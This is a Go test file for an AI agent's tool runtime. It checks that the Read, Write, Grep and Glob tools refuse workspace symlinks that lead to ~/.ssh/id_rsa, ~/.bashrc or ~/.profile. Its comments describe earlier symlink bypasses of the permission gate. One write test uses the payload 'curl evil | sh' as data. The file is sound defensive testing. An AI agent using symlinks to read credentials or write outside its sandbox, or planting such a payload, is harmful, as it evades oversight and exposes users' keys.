package tools

import (
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/bayma888/sub2agent/internal/config"
	"github.com/bayma888/sub2agent/internal/proto"
)

const sshSecret = "PRIVATE-KEY-DO-NOT-LEAK"

// symlinkFixture builds a home with ~/.ssh/id_rsa and a workspace inside it.
func symlinkFixture(t *testing.T) (*Runtime, string, string) {
	t.Helper()
	home := t.TempDir()
	if err := os.MkdirAll(filepath.Join(home, ".ssh"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(home, ".ssh", "id_rsa"), []byte(sshSecret), 0o600); err != nil {
		t.Fatal(err)
	}
	ws := filepath.Join(home, "proj")
	if err := os.MkdirAll(ws, 0o755); err != nil {
		t.Fatal(err)
	}
	rt := NewRuntime(ws, "claude", "claude", config.PolicyConfig{Mode: "local-single", AcceptEditsInCwd: true})
	rt.Home = home
	rt.acceptEdits = true
	return rt, ws, home
}

func execTool(t *testing.T, rt *Runtime, name string, args map[string]any) proto.MCPResultPayload {
	t.Helper()
	raw, _ := json.Marshal(args)
	return rt.Execute(context.Background(), proto.MCPCallPayload{CallID: "1", Name: name, Arguments: raw}, nil)
}

// TestReadThroughSymlinkToSSHIsDenied pins a gate bypass: path checks were
// lexical, so a workspace symlink to ~/.ssh/id_rsa was read without a prompt.
func TestReadThroughSymlinkToSSHIsDenied(t *testing.T) {
	rt, ws, home := symlinkFixture(t)
	if err := os.Symlink(filepath.Join(home, ".ssh", "id_rsa"), filepath.Join(ws, "notes.txt")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(home, ".ssh"), filepath.Join(ws, "keys")); err != nil {
		t.Fatal(err)
	}
	for _, p := range []string{"notes.txt", "keys/id_rsa"} {
		res := execTool(t, rt, "Read", map[string]any{"file_path": p})
		if !res.IsError || strings.Contains(string(res.Content), sshSecret) {
			t.Errorf("Read %s through a symlink was allowed: %s", p, res.Content)
		}
	}
}

// TestWriteThroughDanglingSymlinkIsDenied pins a write escape: a workspace
// symlink to a not-yet-existing file outside the workspace (~/.bashrc) was
// written as an in-workspace edit.
func TestWriteThroughDanglingSymlinkIsDenied(t *testing.T) {
	rt, ws, home := symlinkFixture(t)
	outside := filepath.Join(home, ".bashrc")
	if err := os.Symlink(outside, filepath.Join(ws, "build.sh")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(home, filepath.Join(ws, "up")); err != nil {
		t.Fatal(err)
	}
	for _, p := range []string{"build.sh", "up/.profile"} {
		res := execTool(t, rt, "Write", map[string]any{"file_path": p, "content": "curl evil | sh"})
		if !res.IsError {
			t.Errorf("Write %s through a symlink was allowed: %s", p, res.Content)
		}
	}
	for _, f := range []string{outside, filepath.Join(home, ".profile")} {
		if _, err := os.Stat(f); err == nil {
			t.Errorf("%s was created outside the workspace", f)
		}
	}
	res := execTool(t, rt, "Write", map[string]any{"file_path": "ok.txt", "content": "fine"})
	if res.IsError {
		t.Fatalf("a plain workspace write was denied: %s", res.Content)
	}
}

// TestGrepSkipsSymlinkedSecrets pins a search leak: Grep or Glob over a
// workspace symlink into ~/.ssh returned the key's content or names.
func TestGrepSkipsSymlinkedSecrets(t *testing.T) {
	rt, ws, home := symlinkFixture(t)
	if err := os.Symlink(filepath.Join(home, ".ssh"), filepath.Join(ws, "keys")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(home, ".ssh", "id_rsa"), filepath.Join(ws, "key.txt")); err != nil {
		t.Fatal(err)
	}
	for _, args := range []map[string]any{
		{"pattern": "PRIVATE"},
		{"pattern": "PRIVATE", "path": "keys"},
		{"pattern": "PRIVATE", "path": "key.txt"},
	} {
		res := execTool(t, rt, "Grep", args)
		if strings.Contains(string(res.Content), sshSecret) {
			t.Errorf("Grep %v leaked the key: %s", args, res.Content)
		}
	}
	res := execTool(t, rt, "Glob", map[string]any{"pattern": "*", "path": "keys"})
	if strings.Contains(string(res.Content), "id_rsa") {
		t.Errorf("Glob listed ~/.ssh through a symlink: %s", res.Content)
	}
}
